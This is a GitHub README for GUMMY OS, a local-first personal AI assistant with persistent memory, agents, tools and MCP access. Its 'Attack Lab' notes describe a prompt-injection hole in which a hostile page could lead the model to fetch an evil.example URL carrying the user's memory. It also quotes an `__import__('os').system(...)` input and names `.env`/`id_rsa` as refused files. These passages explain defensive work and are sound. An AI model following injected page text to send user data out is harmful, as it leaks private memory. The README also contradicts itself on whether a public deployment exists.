# GUMMY OS

[![CI](https://github.com/Iqbalmeerajohn/GUMMY-OS/actions/workflows/ci.yml/badge.svg)](https://github.com/Iqbalmeerajohn/GUMMY-OS/actions/workflows/ci.yml)
[![License: MIT](https://img.shields.io/badge/license-MIT-green.svg)](LICENSE)
![Python 3.12](https://img.shields.io/badge/python-3.12-blue.svg)
![Node 22](https://img.shields.io/badge/node-22-blue.svg)
![Local-first](https://img.shields.io/badge/cloud-optional-brightgreen.svg)

> A local-first personal AI operating system: persistent memory, multi-agent
> orchestration, safe tool execution, and durable automation — running entirely
> on your own machine.

Your assistant is called **Gummy**. It learns useful things from your
conversations, keeps them in a local PostgreSQL database, and uses them quietly
— only when they bear on what you just asked.

**No Supabase. No Railway. No Vercel backend. No paid infrastructure.** One
Postgres container, one Ollama daemon, two dev servers.

## See it work

https://github.com/Iqbalmeerajohn/GUMMY-OS/raw/2716be98830e40cef85c908dd99c7724280fffd7/docs/media/gummy-os.mp4

[![GUMMY OS answering from a local document, with the page cited](docs/media/gummy-os-poster.jpg)](docs/media/gummy-os.mp4)

24 seconds, no narration. The middle of it is the part that matters: a question
goes in, the `file_search` tool runs against the local document index, and the
answer comes back carrying `Resume.pdf — page 1`. Nothing in the clip is a
mockup of a feature that does not exist.

---

## What makes it different

**[Try the recorded demo](https://gummy-os.vercel.app/demo)**: no account needed.
**[Use the online copy](https://gummy-os.vercel.app)**: sign up and chat. It runs on
free hosting, so the first visit can take a minute or two to wake the server. Unlike
GUMMY on your own computer, it sends messages to Google's free Gemini service, so do
not enter private information.

| | |
| --- | --- |
| **Proof Mode** | A LangGraph agent plans, searches, checks whether it has enough, answers, then takes its own answer apart and checks every sentence. Unsupported sentences are crossed out. Numbers are compared in code, so the model cannot wave through a wrong one. |
| **Answer without this** | Remove one source and ask again, to see whether it really mattered. |
| **Time Machine** | Drag a slider to see what GUMMY knew about you on any past day. |
| **Attack Lab** | Hostile text against the defences that actually run, including one attack that still works. |
| **Memory for other apps** | An MCP server lets Claude Desktop or Cursor read your memory. They can only *propose* new ones; you approve the exact words. |
| **Scorecard** | One command measures all of this on a small local model and records the demo: [results](docs/SCORECARD.md), [detector training](backend/ml/README.md). |

Building the Attack Lab turned up a real hole. `http_fetch` ran without approval on
any public address, so a hostile page could have made the model open
`https://evil.example/?q=<your memory>`. Now a tool loop only opens addresses it was
given, never ones the model put together
([test](backend/tests/test_http_fetch_exfiltration.py)).

---

## Status

| Area | State |
| --- | --- |
| Backend tests | **1265 passed**, 6 skipped, 0 failed; the 5 Postgres isolation tests run as their own CI job |
| Frontend tests | **30 passed**, 0 failed |
| TypeScript · ESLint | clean |
| `ruff` · `black` · `mypy app` | clean (270 source files) |
| `mypy tests` | 57 pre-existing errors — [reported, not hidden](docs/VERIFICATION_REPORT.md#1-automated-checks) |
| Migrations | 26 Alembic revisions |
| API | 80 endpoints |
| Agents | 6 routed specialists + general + recall |
| Tools | **17 executable**, 2 modeled behind approval, plus any MCP server you attach |
| Reach | Browser, installable PWA, and Telegram |

Every number above was produced by running the thing. See the
[Verification Report](docs/VERIFICATION_REPORT.md) for exact denominators.

---

## Architecture

```mermaid
flowchart TD
    U[User] --> FE[Next.js 16 · localhost:3000]
    FE -->|Bearer JWT · SSE| API[FastAPI · localhost:8000]
    API --> ORCH[Master Orchestrator]

    ORCH --> ROUTER[Deterministic Router]
    ROUTER --> AGENTS

    subgraph AGENTS [Agents]
        CAREER[Career]
        LEARN[Learning]
        RESEARCH[Research]
        AUTO[Automation]
        GEN[General · Planner · Memory · Recall]
    end

    AGENTS --> KNOW[Unified Knowledge<br/>memories + goals + files]
    AGENTS --> LOOP[Tool Loop<br/>registry → policy → executor]

    LOOP --> TOOLS
    subgraph TOOLS [Tools]
        T1[calculator]
        T2[memory_read]
        T3[file_search / file_list]
        T4[web_search]
        T5[current_time]
        T6[automation_create / list]
    end

    KNOW --> DB[(PostgreSQL 16 + pgvector)]
    LOOP --> DB
    ORCH --> DB
    AGENTS --> OLLAMA[Ollama<br/>qwen2.5:3b · nomic-embed-text]
    SCHED[Automation Scheduler] --> DB
```

Every agent shares **one** memory engine, **one** knowledge seam, **one** tool
loop, and **one** orchestrator. Agent identity lives entirely in prompts.

---

## What works

### Memory
Facts are extracted from conversation automatically, consolidated against what
is already known (restatements reinforce; more specific versions supersede), and
retrieved by hybrid ranking — semantic similarity blended with importance,
confidence, and recency.

**Memory stays silent unless relevant.** A measured **0.45 semantic floor**
(calibrated against the real embedding model, not guessed) keeps unrelated
memories out of the prompt entirely, and the prompt tells the model to use
context without announcing it. Ask *"what is the capital of France?"* and zero
memories are injected.

**Instant recall** answers direct questions about stored facts with no model
call at all — sub-second, versus ~3 s generated.

### Agents
Career · Learning · Research · Automation, plus Planner, Memory, General, and a
deterministic Recall agent. Routing is keyword-based, free, and needs no LLM.

**Requests are routed into one of three shapes**, decided grammatically
rather than by keyword counting:

| Shape | Example | What runs |
| --- | --- | --- |
| **SINGLE** | *"Find AI/ML jobs and internships"* | Career only — one task phrased twice |
| **PIPELINE** | *"Find AI jobs **and then** a plan for my biggest gap"* | Career → Learning, findings handed forward |
| **PARALLEL** | *"Find AI/ML jobs **and** research AI agent companies"* | Career ‖ Research, then synthesis |

PIPELINE is the default of the two multi-agent shapes: running independent work
sequentially is merely slower, while running dependent work concurrently means
the second agent answers without what it was supposed to receive. So
independence must be shown — a neutral connective and no back-reference. A
phrase like *"research **the companies**"* points at the previous clause's
result and stays a pipeline.

Measured live: two branches that each take ~10 s **finish 17–19 ms apart**,
against a 19.06 s finish spread for the same pair run as a pipeline.

### Research evidence

**No evidence, no claims about the present.** A question that depends on
current information — "the latest…", "what's new in…", "who is hiring", prices,
versions — is answered with an honest notice when no live results back it,
never from model memory dressed up as a finding.

Search reports *why* it has nothing, and the four reasons are not
interchangeable:

| Status | Meaning | What the user is told |
| --- | --- | --- |
| `AVAILABLE` | live results returned | the answer, with the source websites |
| `UNAVAILABLE` | no provider configured | "Live web search isn't configured on this GUMMY instance" |
| `FAILED` | provider errored | "I couldn't reach live web search just now" |
| `NO_RESULTS` | searched, found nothing | "Live web search returned nothing for this" |

The notice is appended **by code**, not requested from the model — a prompt
instruction is advice a small model can drop, and the user must never be left
believing an unverified answer was checked. Timeless questions ("What is RAG?",
"Compare RAG and fine-tuning") get no notice and no search: over-warning trains
people to ignore the warning.

**Career never invents openings.** Without live evidence it works on the
resume, names target roles and skills, supplies search terms and boards, and
prepares for interviews — but does not claim any company is hiring.

### Tools
A registry → policy → executor path with Green/Yellow/Red tiers, JSON-Schema
validation, per-tool timeouts, a 4-iteration loop cap, and redacted audit rows.
The calculator parses with an AST allowlist — `eval` is never used, so
`__import__('os').system(...)` is rejected at parse level.

**Approved actions now run.** Green tools execute immediately; Yellow and Red
create a previewed approval and execute *only* once you approve, from the
stored preview rather than the approve request — so an approval authorises the
exact call you read, not whatever arrives later. Red (`shell_exec`) requires
per-action approval and no standing allowance can cover it.

**Machine-facing tools are workspace-scoped.** `git_status` / `git_log` /
`git_diff`, `workspace_read` / `workspace_list` (Green), `workspace_write`
(Yellow) and `shell_exec` (Red) resolve every path through one boundary:
`GUMMY_WORKSPACE_ROOTS`. Empty by default, which means they refuse everything —
a missing variable is never the difference between a sandbox and your whole
disk. Paths resolve and follow symlinks *before* containment, so neither `..`
nor a link escapes, and names like `.env` or `id_rsa` are refused inside an
allowed root.

`shell_exec` runs one program with arguments via `shlex` + argv — **not a
shell**. Pipes, `;`, `&&` and redirection are rejected rather than executed, so
the entire shell-injection class does not apply. There is no command allowlist,
deliberately: `python` and `git` both trivially run arbitrary code, so a list
of program names would be reassurance rather than security. The boundary is the
human approval and the workspace root.

`http_fetch` reads one page so an agent can stop answering from search
snippets. Every hop is resolved to its IPs and refused unless all of them are
public, and redirects are followed manually so a public host cannot bounce the
request to `127.0.0.1` after the first check passed.

### External tools (MCP)
Any [Model Context Protocol](https://modelcontextprotocol.io) server can be
attached in `GUMMY_MCP_SERVERS`. Tools are discovered **once at startup and
then the catalog is sealed** — a running process never gains a capability, so
the set of things GUMMY can do is decided by a human and fixed for the life of
the process.

A server does not get to say how dangerous it is: everything it exposes is
Yellow unless you list it in that server's `green` array. Tools are namespaced
`mcp__<server>__<tool>`, so two servers cannot collide and nothing external can
shadow a built-in.

The other direction works too. To give another app your memory, add this to its MCP
settings:

```json
{ "mcpServers": { "gummy": { "command": "python", "args": ["-m", "app.mcp_server"], "cwd": "<repo>/backend" } } }
```

### Energy and cost
The claim that running your own model is cheaper is measured rather than
asserted. GPU power is sampled during generation and integrated into joules —
not tokens multiplied by a constant, because a partly CPU-offloaded model draws
a very different profile from one resident in VRAM. Each run reports what it
drew, what the electricity cost, and what the same tokens would have cost on a
hosted frontier model.

It is careful about what it does not know: only the GPU rail is measured (so
the figure is a floor, not a total), idle draw is included rather than
subtracted, and on a machine with no NVIDIA GPU there are simply **no joules**
rather than a fabricated estimate.

### Telegram
Gummy on your phone, with the model and the database still on your hardware.
Long polling, not webhooks: the machine only makes outbound connections, so
nothing is exposed and no port is opened. Each chat maps to a persistent
conversation, so context survives restarts.

The allowlist is not optional — the worker refuses to start without one. A bot
token addresses a globally reachable endpoint, so an empty allowlist would let
any Telegram user talk to your assistant with your memory and your tools.

### Automation
Reminders and recurring check-ins persisted in PostgreSQL, **surviving a
restart** — verified by restarting the backend and re-querying. Duplicate
execution is prevented by a unique constraint, not by careful sequencing.

They run inside GUMMY and **do not send email or create calendar events.**

### Authentication
GUMMY is its own identity provider: HS256 JWTs, PBKDF2 at 600k iterations,
rotating hashed refresh tokens, and Row-Level Security on all 25 tenant tables.
Verified live: **26/26** checks including two-user isolation.

**Password recovery works offline.** Reset tokens are stored only as a SHA-256
hash, are single-use, expire in 45 minutes, and revoke every session on the
account when redeemed. `forgot-password` returns a byte-identical response for
known and unknown addresses, so it cannot be used to discover who has an
account. With no email provider configured the reset link is written to the
backend log tagged `[GUMMY AUTH]` — the whole flow is testable locally, and
nothing ever claims an email was sent when none was. Verified live: **19/19**,
plus the full browser round trip.

---

## Quickstart

**Windows** — one command, from a cold machine. It starts Docker, waits for
Postgres, checks the schema, starts Ollama, the backend and the frontend in
dependency order, and opens the app:

```bash
.\gummy
```

`.\gummy stop` · `.\gummy rebuild` · `.\gummy dev`

The `.\` is not optional. PowerShell never searches the current directory for
commands, and Command Prompt stops doing so when
`NoDefaultCurrentDirectoryInExePath` is set — which it is on some Windows
installs. Without the prefix the shell reports `'gummy' is not recognized`,
which reads like a missing file rather than a lookup rule.

Everything else — including macOS and Linux — is below.

---

## Running locally

**Local development only.** There is no public deployment — GUMMY runs on your
machine by design, because the point of the product is that your memory never
leaves it. The URLs below are not reachable by anyone else.

### Prerequisites
Docker · Python 3.12 · Node 22 · [Ollama](https://ollama.com)

```bash
ollama pull qwen2.5:3b
ollama pull nomic-embed-text
```

### Start

```bash
docker compose up -d
```

```bash
cd backend && cp .env.example .env && uv sync && uv run alembic upgrade head && uv run python scripts/serve.py
```

```bash
cd frontend && npm install && npm run dev
```

| | URL |
| --- | --- |
| App (local) | **http://localhost:3000** |
| API (local) | **http://localhost:8000** |
| Swagger | **http://localhost:8000/docs** |
| Health | **http://localhost:8000/health** |

### Environment

Everything required is local. All external providers are optional.

| Variable | Purpose | Required |
| --- | --- | --- |
| `DATABASE_URL` | App connection (`gummy_app`, RLS-enforced) | yes |
| `DIRECT_DATABASE_URL` | Migrations + auth (owner role) | yes |
| `GUMMY_JWT_SECRET` | Token signing | yes |
| `LLM_PROVIDER` / `OLLAMA_MODEL` | Defaults to local Ollama | — |
| `EMBEDDINGS_PROVIDER` | Defaults to `nomic-embed-text` (768-d) | — |
| `GUMMY_OWNER_MODE` | Skips the login screen — **also disables sign-out** | leave `false` |
| `GOOGLE_CLIENT_ID` / `_SECRET` | Enables the Google button | optional |
| `AUTH_EMAIL_MODE` | `console` (log the reset link) or `smtp` | — |
| `SMTP_*` | Real email delivery, only when mode is `smtp` | optional |
| `TAVILY_API_KEY` | Enables live web search (with `AGENTS_WEB_SEARCH_ENABLED=true`) | optional |
| `OPENAI_API_KEY` / `ANTHROPIC_API_KEY` | Alternative model providers | optional |

Never commit `.env`. `.env.example` carries empty placeholders only.

---

## Documentation

| Document | Contents |
| --- | --- |
| [Verification Report](docs/VERIFICATION_REPORT.md) | Every metric, with commands and denominators |
| [Authentication](docs/AUTHENTICATION.md) | Sessions, sign-out, Google OAuth, isolation |
| [Agent Workforce](docs/AGENT_WORKFORCE.md) | The four agents and durable automation |
| [Multi-Agent Delegation](docs/MULTI_AGENT_DELEGATION.md) | Compound routing and hand-offs |
| [Tool System](docs/TOOL_SYSTEM.md) | Registry, policy, executor, the loop |
| [Architecture](docs/GUMMY_OS_ARCHITECTURE.md) | Layer-by-layer (M8.5 history) |
| [Résumé Summary](docs/RESUME_PROJECT_SUMMARY.md) | Positioning and talking points |
| [Roadmap](docs/FUTURE_ROADMAP.md) | What comes next |

Documents numbered `01`–`10` are release notes and describe the state at the
time they were written.

---

## Limitations

Stated plainly, because a README that hides these is not useful.

- **Google sign-in is verified for an existing account** (full browser round
  trip). Creating a brand-new Google-only account is untested.
- **Password-reset email is verified against Gmail** via SMTP; other relays
  are untested.
- **Document retrieval is hybrid** — vector similarity fused with Postgres
  full-text, gated by a floor calibrated against real embeddings (0.50, see
  [docs/KNOWLEDGE_RAG.md](docs/KNOWLEDGE_RAG.md)). The floor was measured on
  controlled fixtures, not a corpus of real user documents, and the relevant
  and no-answer distributions overlap slightly, so a small number of true
  positives are dropped and one semantic collision survives.
- **Live web search runs through Tavily** and is verified working. Without
  `TAVILY_API_KEY` the offline placeholder stays installed and every
  current-information question is answered with an explicit "I can't verify
  this" rather than a guess.
- **Auth email is console-mode locally.** SMTP is implemented and unit-tested,
  but no real send has been performed from this machine.
- **Rate limits run in production only**, and are kept in memory, so they reset when
  the server restarts and cover a single server process.
- **Automations run only while GUMMY is running**, and there is no notification
  channel — a fired reminder appears in the Automations panel.
- **No connectors.** Gmail, Calendar, GitHub, Slack are not implemented; only
  `.ics` calendar import exists.
- **The online copy is smaller than the real thing.** It answers with Gemini, shares one
  free daily quota between all visitors, sleeps after 15 quiet minutes, and does not send
  password-reset email. Automations stop while it sleeps. Original uploaded files are lost
  when it restarts, though their indexed text is kept. The setup is in
  [render.yaml](render.yaml).
- **The attack detector misses about one attack in five**, and a planted opinion
  that needs no tool is not blocked at all. See [ml/README](backend/ml/README.md).
- **Proof Mode's checker is strict.** It rejected 12 of 12 false claims and also 3 of
  12 true ones, so a crossed-out sentence means "not proven", not "false".
- **Tokens live in localStorage**, a deliberate trade for the `:3000`→`:8000`
  split.

---

## Roadmap

1. **Model gateway tiering** — per-call provider selection; `qwen3:8b` is
   already on disk as the local complex tier.
2. **Connector credentials** — an encrypted token store, unblocking Gmail and
   Drive.
3. **LangGraph**, evaluated only once the tool loop and delegation are proven.

---

## Stack

Python 3.12 · FastAPI · SQLAlchemy 2.0 async · Alembic · PostgreSQL 16 ·
pgvector · Ollama · Next.js 16 · React 19 · TypeScript · Tailwind v4 ·
TanStack Query

---

## License

MIT — see [LICENSE](LICENSE).
